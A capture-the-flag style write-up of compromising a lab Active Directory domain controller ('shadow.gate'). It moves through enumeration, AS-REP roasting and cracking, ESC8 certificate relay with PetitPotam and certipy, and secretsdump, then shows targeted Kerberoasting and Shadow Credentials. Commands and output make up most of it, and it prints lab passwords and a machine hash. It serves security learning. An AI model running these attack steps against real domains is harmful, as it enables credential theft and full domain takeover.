|   DNS_Tree_Name: shadow.gate
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-05T12:07:23+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
62771/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
62773/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
62783/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
62798/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
62815/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
62828/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-05T12:07:22
|_  start_date: N/A
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 28421/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 47410/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 14618/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 38134/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
```

Services : `HTTP , SMB , LDAP , RPC , RDP`

Domain : `shadow.gate`

* First let’s generate hosts file

```
nxc smb 10.1.25.167 --generate-hosts-file /etc/hosts
```

```
└─# nxc smb 10.1.25.167 --generate-hosts-file /etc/hosts
SMB         10.1.25.167     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:shadow.gate) (signing:True) (SMBv1:None) (Null Auth:True)
```

### LDAP

```
ldapsearch -x -H ldap://dc01.shadow.gate -s base -b "" "(objectClass=*)" "*"
```

```
└─# ldapsearch -x -H ldap://dc01.shadow.gate -s base -b "" "(objectClass=*)" "*"
# extended LDIF
#
# LDAPv3
# base <> with scope baseObject
# filter: (objectClass=*)
# requesting: *
#

#
dn:
domainFunctionality: 7
forestFunctionality: 7
domainControllerFunctionality: 7
rootDomainNamingContext: DC=shadow,DC=gate
ldapServiceName: shadow.gate:dc01$@SHADOW.GATE
isGlobalCatalogReady: TRUE
supportedSASLMechanisms: GSSAPI
supportedSASLMechanisms: GSS-SPNEGO
supportedSASLMechanisms: EXTERNAL
supportedSASLMechanisms: DIGEST-MD5
supportedLDAPVersion: 3
supportedLDAPVersion: 2
supportedLDAPPolicies: MaxPoolThreads
supportedLDAPPolicies: MaxPercentDirSyncRequests
supportedLDAPPolicies: MaxDatagramRecv
supportedLDAPPolicies: MaxReceiveBuffer
supportedLDAPPolicies: MaxPreAuthReceiveBuffer
supportedLDAPPolicies: InitRecvTimeout
supportedLDAPPolicies: MaxConnections
supportedLDAPPolicies: MaxConnIdleTime
supportedLDAPPolicies: MaxPageSize
supportedLDAPPolicies: MaxBatchReturnMessages
supportedLDAPPolicies: MaxQueryDuration
supportedLDAPPolicies: MaxDirSyncDuration
supportedLDAPPolicies: MaxTempTableSize
supportedLDAPPolicies: MaxResultSetSize
supportedLDAPPolicies: MinResultSets
supportedLDAPPolicies: MaxResultSetsPerConn
supportedLDAPPolicies: MaxNotificationPerConn
supportedLDAPPolicies: MaxValRange
supportedLDAPPolicies: MaxValRangeTransitive
supportedLDAPPolicies: ThreadMemoryLimit
supportedLDAPPolicies: SystemMemoryLimitPercent
supportedControl: 1.2.840.113556.1.4.319
supportedControl: 1.2.840.113556.1.4.801
supportedControl: 1.2.840.113556.1.4.473
supportedControl: 1.2.840.113556.1.4.528
supportedControl: 1.2.840.113556.1.4.417
supportedControl: 1.2.840.113556.1.4.619
supportedControl: 1.2.840.113556.1.4.841
supportedControl: 1.2.840.113556.1.4.529
supportedControl: 1.2.840.113556.1.4.805
supportedControl: 1.2.840.113556.1.4.521
supportedControl: 1.2.840.113556.1.4.970
supportedControl: 1.2.840.113556.1.4.1338
supportedControl: 1.2.840.113556.1.4.474
supportedControl: 1.2.840.113556.1.4.1339
supportedControl: 1.2.840.113556.1.4.1340
supportedControl: 1.2.840.113556.1.4.1413
supportedControl: 2.16.840.1.113730.3.4.9
supportedControl: 2.16.840.1.113730.3.4.10
supportedControl: 1.2.840.113556.1.4.1504
supportedControl: 1.2.840.113556.1.4.1852
supportedControl: 1.2.840.113556.1.4.802
supportedControl: 1.2.840.113556.1.4.1907
supportedControl: 1.2.840.113556.1.4.1948
supportedControl: 1.2.840.113556.1.4.1974
supportedControl: 1.2.840.113556.1.4.1341
supportedControl: 1.2.840.113556.1.4.2026
supportedControl: 1.2.840.113556.1.4.2064
supportedControl: 1.2.840.113556.1.4.2065
supportedControl: 1.2.840.113556.1.4.2066
supportedControl: 1.2.840.113556.1.4.2090
supportedControl: 1.2.840.113556.1.4.2205
supportedControl: 1.2.840.113556.1.4.2204
supportedControl: 1.2.840.113556.1.4.2206
supportedControl: 1.2.840.113556.1.4.2211
supportedControl: 1.2.840.113556.1.4.2239
supportedControl: 1.2.840.113556.1.4.2255
supportedControl: 1.2.840.113556.1.4.2256
supportedControl: 1.2.840.113556.1.4.2309
supportedControl: 1.2.840.113556.1.4.2330
supportedControl: 1.2.840.113556.1.4.2354
supportedCapabilities: 1.2.840.113556.1.4.800
supportedCapabilities: 1.2.840.113556.1.4.1670
supportedCapabilities: 1.2.840.113556.1.4.1791
supportedCapabilities: 1.2.840.113556.1.4.1935
supportedCapabilities: 1.2.840.113556.1.4.2080
supportedCapabilities: 1.2.840.113556.1.4.2237
subschemaSubentry: CN=Aggregate,CN=Schema,CN=Configuration,DC=shadow,DC=gate
serverName: CN=DC01,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configur
 ation,DC=shadow,DC=gate
schemaNamingContext: CN=Schema,CN=Configuration,DC=shadow,DC=gate
namingContexts: DC=shadow,DC=gate
namingContexts: CN=Configuration,DC=shadow,DC=gate
namingContexts: CN=Schema,CN=Configuration,DC=shadow,DC=gate
namingContexts: DC=DomainDnsZones,DC=shadow,DC=gate
namingContexts: DC=ForestDnsZones,DC=shadow,DC=gate
isSynchronized: TRUE
highestCommittedUSN: 53319
dsServiceName: CN=NTDS Settings,CN=DC01,CN=Servers,CN=Default-First-Site-Name,
 CN=Sites,CN=Configuration,DC=shadow,DC=gate
dnsHostName: DC01.shadow.gate
defaultNamingContext: DC=shadow,DC=gate
currentTime: 20261205120931.0Z
configurationNamingContext: CN=Configuration,DC=shadow,DC=gate

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1
```

* We got nothing from `LDAP`

### SMB

* We try to enumerate `shares` and `users`

```
nxc smb 10.1.25.167 -u 'Guest' -p '' --shares
```

```
└─# nxc smb 10.1.25.167 -u 'Guest' -p '' --shares
SMB         10.1.25.167     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:shadow.gate) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.25.167     445    DC01             [-] shadow.gate\Guest: STATUS_ACCOUNT_DISABLED
```

```
nxc smb 10.1.25.167 -u '' -p '' --shares
```

```
└─# nxc smb 10.1.25.167 -u '' -p '' --shares
SMB         10.1.25.167     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:shadow.gate) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.25.167     445    DC01             [+] shadow.gate\:
SMB         10.1.25.167     445    DC01             [-] Error enumerating shares: STATUS_ACCESS_DENIED

```

```
nxc smb 10.1.25.167 -u '' -p '' --users
```

```
└─# nxc smb 10.1.25.167 -u '' -p '' --users

SMB         10.1.25.167     445    DC01             [] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:shadow.gate) (signing:True) (SMBv1:None) (Null Auth:True)

SMB         10.1.25.167     445    DC01             [+] shadow.gate\:

SMB         10.1.25.167     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-

SMB         10.1.25.167     445    DC01             Administrator                 2026-01-11 11:33:05 0       Built-in account for administering the computer/domain

SMB         10.1.25.167     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain

SMB         10.1.25.167     445    DC01             krbtgt                        2026-01-12 02:45:27 0       Key Distribution Center Service Account

SMB         10.1.25.167     445    DC01             ATHENA                        2026-03-04 15:23:19 0

SMB         10.1.25.167     445    DC01             mbrownlee                     2026-03-04 15:24:05 0

SMB         10.1.25.167     445    DC01             bbrown                        2026-01-15 14:24:07 0

SMB         10.1.25.167     445    DC01             jtrueblood                    2026-04-28 18:14:47 0

SMB         10.1.25.167     445    DC01             jsmith                        2026-03-04 15:26:29 0

SMB         10.1.25.167     445    DC01             clocke                        2026-03-04 15:24:32 0

SMB         10.1.25.167     445    DC01             tclarke                       2026-03-04 15:25:33 0

SMB         10.1.25.167     445    DC01             jbradford                     2026-03-04 15:24:59 0

SMB         10.1.25.167     445    DC01             amoss                         2026-03-04 15:25:52 0

SMB         10.1.25.167     445    DC01             [] Enumerated 12 local users: SHADOW
```

* Finally we were able to enumerate `users`

### RPC

```
rpcclient -U '%'  10.1.25.167
```

```
└─# rpcclient -U '%'  10.1.25.167
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[ATHENA] rid:[0x44f]
user:[mbrownlee] rid:[0x450]
user:[bbrown] rid:[0x455]
user:[jtrueblood] rid:[0x456]
user:[jsmith] rid:[0x458]
user:[clocke] rid:[0x459]
user:[tclarke] rid:[0x45a]
user:[jbradford] rid:[0x45b]
user:[amoss] rid:[0x45c]
rpcclient $> querydispinfo
index: 0xeda RID: 0x1f4 acb: 0x00000210 Account: Administrator	Name: (null)	Desc: Built-in account for administering the computer/domain
index: 0xff6 RID: 0x45c acb: 0x00000210 Account: amoss	Name: Angela Moss	Desc: (null)
index: 0xfe9 RID: 0x44f acb: 0x00000210 Account: ATHENA	Name: ATHENA	Desc: (null)
index: 0xfef RID: 0x455 acb: 0x00000210 Account: bbrown	Name: Bob Brown	Desc: (null)
index: 0xff3 RID: 0x459 acb: 0x00000210 Account: clocke	Name: Caroline Locke	Desc: (null)
index: 0xedb RID: 0x1f5 acb: 0x00000215 Account: Guest	Name: (null)	Desc: Built-in account for guest access to the computer/domain
index: 0xff5 RID: 0x45b acb: 0x00000210 Account: jbradford	Name: John Bradford	Desc: (null)
index: 0xff2 RID: 0x458 acb: 0x00000210 Account: jsmith	Name: John Smith	Desc: (null)
index: 0xff0 RID: 0x456 acb: 0x00010210 Account: jtrueblood	Name: James Trueblood	Desc: (null)
index: 0xf10 RID: 0x1f6 acb: 0x00000011 Account: krbtgt	Name: (null)	Desc: Key Distribution Center Service Account
index: 0xfea RID: 0x450 acb: 0x00000210 Account: mbrownlee	Name: Marcel Brownlee	Desc: (null)
index: 0xff4 RID: 0x45a acb: 0x00000210 Account: tclarke	Name: Todd Clarke	Desc: (null)
rpcclient $> querydominfo
Domain:		SHADOW
Server:		
Comment:	
Total Users:	46
Total Groups:	0
Total Aliases:	16
Sequence No:	1
Force Logoff:	18446744073709551615
Domain Server State:	0x1
Server Role:	ROLE_DOMAIN_PDC
Unknown 3:	0x0
rpcclient $> getdompwinfo
min_password_length: 8
password_properties: 0x00000008
	DOMAIN_PASSWORD_LOCKOUT_ADMINS
rpcclient $> exit
```

## Access as jtrueblood

* I have made a `usernames.txt` file using `nxc`

```
nxc smb shadow.gate -u '' -p '' --users --users-export usernames.txt
```

```
└─# nxc smb shadow.gate -u '' -p '' --users --users-export usernames.txt
SMB         10.1.25.167     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:shadow.gate) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.25.167     445    DC01             [+] shadow.gate\:
SMB         10.1.25.167     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                   
SMB         10.1.25.167     445    DC01             Administrator                 2026-01-11 11:33:05 0       Built-in account for administering the computer/domain
SMB         10.1.25.167     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.1.25.167     445    DC01             krbtgt                        2026-01-12 02:45:27 0       Key Distribution Center Service Account
SMB         10.1.25.167     445    DC01             ATHENA                        2026-03-04 15:23:19 0
SMB         10.1.25.167     445    DC01             mbrownlee                     2026-03-04 15:24:05 0
SMB         10.1.25.167     445    DC01             bbrown                        2026-01-15 14:24:07 0
SMB         10.1.25.167     445    DC01             jtrueblood                    2026-04-28 18:14:47 0
SMB         10.1.25.167     445    DC01             jsmith                        2026-03-04 15:26:29 0
SMB         10.1.25.167     445    DC01             clocke                        2026-03-04 15:24:32 0
SMB         10.1.25.167     445    DC01             tclarke                       2026-03-04 15:25:33 0
SMB         10.1.25.167     445    DC01             jbradford                     2026-03-04 15:24:59 0
SMB         10.1.25.167     445    DC01             amoss                         2026-03-04 15:25:52 0
SMB         10.1.25.167     445    DC01             [*] Enumerated 12 local users: SHADOW
SMB         10.1.25.167     445    DC01             [*] Writing 12 local users to usernames.txt
```

* I tried to check for `asrep` roasting

```
└─# nxc ldap shadow.gate -u usernames.txt -p '' --asreproast asrep_hashes.txt
LDAP        10.1.25.167     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:shadow.gate) (signing:None) (channel binding:Never)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
LDAP        10.1.25.167     389    DC01             <REDACTED>
```

* We were able to get `asrep` hash for the user `jtrueblood`
* I tried to crack the hash with `john`

```
└─# john asrep_hashes.txt -w=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23 [MD4 HMAC-MD5 RC4 / PBKDF2 HMAC-SHA1 AES 512/512 AVX-512 16x])
Cost 1 (etype) is 23 for all loaded hashes
Will run 32 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
<REDACTED>   ($krb5asrep$23$jtrueblood@SHADOW.GATE)
1g 0:00:00:01 DONE (2026-12-05 17:55) 0.7194g/s 6895Kp/s 6895Kc/s 6895KC/s bluefin-aey..blessings8
Use the "--show" option to display all of the cracked passwords reliably
```

* I tried to now enumerate `shares` now

```
 └─# nxc smb shadow.gate -u jtrueblood -p blood_brothers --shares
SMB         10.1.25.167     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:shadow.gate) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.25.167     445    DC01             [+] shadow.gate\jtrueblood:blood_brothers
SMB         10.1.25.167     445    DC01             [*] Enumerated shares
SMB         10.1.25.167     445    DC01             Share           Permissions     Remark
SMB         10.1.25.167     445    DC01             -----           -----------     ------
SMB         10.1.25.167     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.25.167     445    DC01             C$                              Default share
SMB         10.1.25.167     445    DC01             CertEnroll      READ            Active Directory Certificate Services share
SMB         10.1.25.167     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.25.167     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.25.167     445    DC01             SYSVOL          READ            Logon server share
```

* We don’t find anything interesting!

## Access as DC01$

* I ran `certipy-ad` with the user `jtrueblood` creds

```
└─# certipy-ad find -u jtrueblood -p <REDACTED> -dc-ip 10.1.25.167 -vuln -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 0 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 0 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'shadow-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'shadow-DC01-CA'
[*] Checking web enrollment for CA 'shadow-DC01-CA' @ 'DC01.shadow.gate'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : shadow-DC01-CA
    DNS Name                            : DC01.shadow.gate
    Certificate Subject                 : CN=shadow-DC01-CA, DC=shadow, DC=gate
    Certificate Serial Number           : 749A4BA2BEA3CFBC41ECDFAEE502E46C
    Certificate Validity Start          : 2026-01-12 02:50:31+00:00
    Certificate Validity End            : 2046-01-12 03:00:31+00:00
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : SHADOW.GATE\Administrators
      Access Rights
        ManageCa                        : SHADOW.GATE\Administrators
                                          SHADOW.GATE\Domain Admins
                                          SHADOW.GATE\Enterprise Admins
        ManageCertificates              : SHADOW.GATE\Administrators
                                          SHADOW.GATE\Domain Admins
                                          SHADOW.GATE\Enterprise Admins
        Enroll                          : SHADOW.GATE\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates                   : [!] Could not find any certificate templates
```

* We find `esc-8` vulnerability

{% embed url="https://www.hackingarticles.in/adcs-esc8-ntlm-relay-to-ad-cs-http-endpoints/" %}

* We use `PetitPotam.py` along with `certipy-ad relay` and `certipy-ad auth` to exploit this

{% embed url="https://github.com/topotam/PetitPotam/blob/main/PetitPotam.py" %}

```
python3 PetitPotam.py -u jtrueblood -p blood_brothers 10.200.132.225 10.1.25.167
```

```
└─# python3 PetitPotam.py -u jtrueblood -p blood_brothers 10.200.132.225 10.1.25.167
/home/akhilbangaru/Hack_Smarter/Hunter/ShadowGate/certipy/../PetitPotam.py:23: SyntaxWarning: "\ " is an invalid escape sequence. Such sequences will not work in the future. Did you mean "\\ "? A raw string is also an option.
  | _ \   ___    | |_     (_)    | |_     | _ \   ___    | |_    __ _    _ __

              ___            _        _      _        ___            _
             | _ \   ___    | |_     (_)    | |_     | _ \   ___    | |_    __ _    _ __
             |  _/  / -_)   |  _|    | |    |  _|    |  _/  / _ \   |  _|  / _` |  | '  \
            _|_|_   \___|   _\__|   _|_|_   _\__|   _|_|_   \___/   _\__|  \__,_|  |_|_|_|
          _| """ |_|"""""|_|"""""|_|"""""|_|"""""|_| """ |_|"""""|_|"""""|_|"""""|_|"""""|
          "`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'"`-0-0-'

              PoC to elicit machine account authentication via some MS-EFSRPC functions
                                      by topotam (@topotam77)

                     Inspired by @tifkin_ & @elad_shamir previous work on MS-RPRN

Trying pipe lsarpc
[-] Connecting to ncacn_np:10.1.25.167[\PIPE\lsarpc]
[+] Connected!
[+] Binding to c681d488-d850-11d0-8c52-00c04fd90f7e
[+] Successfully bound!
[-] Sending EfsRpcOpenFileRaw!
[-] Got RPC_ACCESS_DENIED!! EfsRpcOpenFileRaw is probably PATCHED!
[+] OK! Using unpatched function!
[-] Sending EfsRpcEncryptFileSrv!
[+] Got expected ERROR_BAD_NETPATH exception!!
[+] Attack worked!
```

```
certipy-ad relay -target 10.1.25.167 -template DomainController
```

```
└─# certipy-ad relay -target 10.1.25.167 -template DomainController
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting http://10.1.25.167/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] (SMB): Received connection from 10.1.25.167, attacking target http://10.1.25.167
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] (SMB): Authenticating connection from /@10.1.25.167 against http://10.1.25.167 SUCCEED [1]
[-] Failed to run attack: Attribute's length must be >= 1 and <= 64, but it was 0
[-] Use -debug to print a stacktrace
[*] (SMB): Received connection from 10.1.25.167, attacking target http://10.1.25.167
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] (SMB): Authenticating connection from /@10.1.25.167 against http://10.1.25.167 SUCCEED [2]
[-] Failed to run attack: Attribute's length must be >= 1 and <= 64, but it was 0
[-] Use -debug to print a stacktrace
^C
[*] Exiting...

```

* I was kept getting this issue with `certipy-ad relay` then i have asked chatgpt it found a workaround and found this issue documented and has a issue request on github

{% embed url="https://github.com/ly4k/Certipy/issues/372" %}

{% embed url="https://github.com/ly4k/Certipy/issues/342" %}

* The workaround is you completely skip `certpy-ad` relay and use `impacket-ntlmrelayx` or add this paramter `-subject 'CN=DC01.shadow.gate'`

{% embed url="https://github.com/ly4k/Certipy/pull/366" %}

{% embed url="https://github.com/ly4k/Certipy/pull/390" %}

```
certipy-ad relay -target 10.1.25.167 -template DomainController -subject 'CN=DC01.shadow.gate'
```

```
└─# certipy-ad relay -target 10.1.25.167 -template DomainController -subject 'CN=DC01.shadow.gate'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting http://10.1.25.167/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] (SMB): Received connection from 10.1.25.167, attacking target http://10.1.25.167
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] (SMB): Authenticating connection from /@10.1.25.167 against http://10.1.25.167 SUCCEED [1]
[*] Requesting certificate for '\\' based on the template 'DomainController'
[*] http:///@10.1.25.167 [1] -> HTTP Request: POST http://10.1.25.167/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Certificate issued with request ID 7
[*] Retrieving certificate for request ID: 7
[*] http:///@10.1.25.167 [1] -> HTTP Request: GET http://10.1.25.167/certsrv/certnew.cer?ReqID=7 "HTTP/1.1 200 OK"
[*] Got certificate with subject: CN=DC01.shadow.gate
[*] Got certificate with DNS Host Name 'DC01.shadow.gate'
[*] Certificate object SID is 'S-1-5-21-243493930-1113464705-3012771586-1000'
[*] Saving certificate and private key to 'dc01.pfx'
[*] Wrote certificate and private key to 'dc01.pfx'
[*] Exiting...

```

* Now we get `dc01$` NTLM hash

```
certipy-ad auth -pfx dc01.pfx -dc-ip 10.1.25.167
```

```
└─# certipy-ad auth -pfx dc01.pfx -dc-ip 10.1.25.167
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC01.shadow.gate'
[*]     Security Extension SID: 'S-1-5-21-243493930-1113464705-3012771586-1000'
[*] Using principal: 'dc01$@shadow.gate'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
[*] Wrote credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
[*] Got hash for 'dc01$@shadow.gate': aad3b435b51404eeaad3b435b51404ee:99cdfdc8af1190e4adc39b18102644ca

```

* I ran `secretsdump` with those creds

```
impacket-secretsdump 'shadow.gate/dc01$@10.1.25.167' -hashes <REDACTED>
```

![secretsdump](<../.gitbook/assets/image (10).png>)

## Extra Part

* I ran `nxc` to get `bloodhound` data with the creds of `jtrueblood`

```
nxc ldap 10.1.25.167 -u jtrueblood -p blood_brothers --bloodhound -c all -d shadow.gate --dns-server 10.1.25.167
```

```
└─# nxc ldap 10.1.25.167 -u jtrueblood -p blood_brothers --bloodhound -c all -d shadow.gate --dns-server 10.1.25.167
LDAP        10.1.25.167     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:shadow.gate) (signing:None) (channel binding:Never)
LDAP        10.1.25.167     389    DC01             [+] shadow.gate\jtrueblood:blood_brothers
LDAP        10.1.25.167     389    DC01             Resolved collection methods: rdp, session, acl, trusts, psremote, group, dcom, localadmin, objectprops, container
LDAP        10.1.25.167     389    DC01             Done in 0M 47S
LDAP        10.1.25.167     389    DC01             Compressing output into /root/.nxc/logs/DC01_10.1.25.167_2026-12-05_180238_bloodhound.zip
```

* We find that the user `jtrueblood` has `generic write` perms over the user `bbrown`

![Jtrueblood has generic write permission over the user bbrown](<../.gitbook/assets/image 1 (9).png>)

* We can exploit this using two ways

1. targetedKerberoast
2. ShadowCredentials Attack

### TargetedKerberoast

{% embed url="https://github.com/ShutdownRepo/targetedKerberoast/blob/main/targetedKerberoast.py" %}

```
python3 targetedKerberoast.py -d shadow.gate -u jtrueblood -p <REDACTED> --request-user bbrown -f john
```

```
└─# python3 targetedKerberoast.py -d shadow.gate -u jtrueblood -p <REDACTED> --request-user bbrown -f john
[*] Starting kerberoast attacks
[*] Attacking user (bbrown)
[+] Printing hash for (bbrown)
bbrown:$krb5tgs$23$*bbrown$SHADOW.GATE$shadow.gate/bbrown*$<REDACTED>
```

* We crack it using `john`

```
john bbrown_krb.hash -w=/usr/share/wordlists/rockyou.txt
```

```
└─# john bbrown_krb.hash -w=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS-REP etype 23 [MD4 HMAC-MD5 RC4])
Will run 32 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
12345678         (bbrown)
1g 0:00:00:00 DONE (2026-12-05 18:26) 100.0g/s 819200p/s 819200c/s 819200C/s 123456..whitetiger
Use the "--show" option to display all of the cracked passwords reliably
Session completed

```

### Shadow Credentials

* Using this attack we can get `NT` hash of the account which we have `generic write` permission over

```
certipy-ad shadow auto -u jtrueblood -p <REDACTED> -account bbrown -dc-ip 10.1.25.167
```

```
└─# certipy-ad shadow auto -u jtrueblood -p <REDACTED> -account bbrown -dc-ip 10.1.25.167
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'bbrown'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID '605464cc5d2642d9b2880e7e34afce10'
[*] Adding Key Credential with device ID '605464cc5d2642d9b2880e7e34afce10' to the Key Credentials for 'bbrown'
[*] Successfully added Key Credential with device ID '605464cc5d2642d9b2880e7e34afce10' to the Key Credentials for 'bbrown'
[*] Authenticating as 'bbrown' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'bbrown@shadow.gate'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'bbrown.ccache'
[*] Wrote credential cache to 'bbrown.ccache'
[*] Trying to retrieve NT hash for 'bbrown'
[*] Restoring the old Key Credentials for 'bbrown'
[*] Successfully restored the old Key Credentials for 'bbrown'
[*] NT hash for 'bbrown': <REDACTED>
```

<figure><img src="../.gitbook/assets/image (16).png" alt=""><figcaption></figcaption></figure>
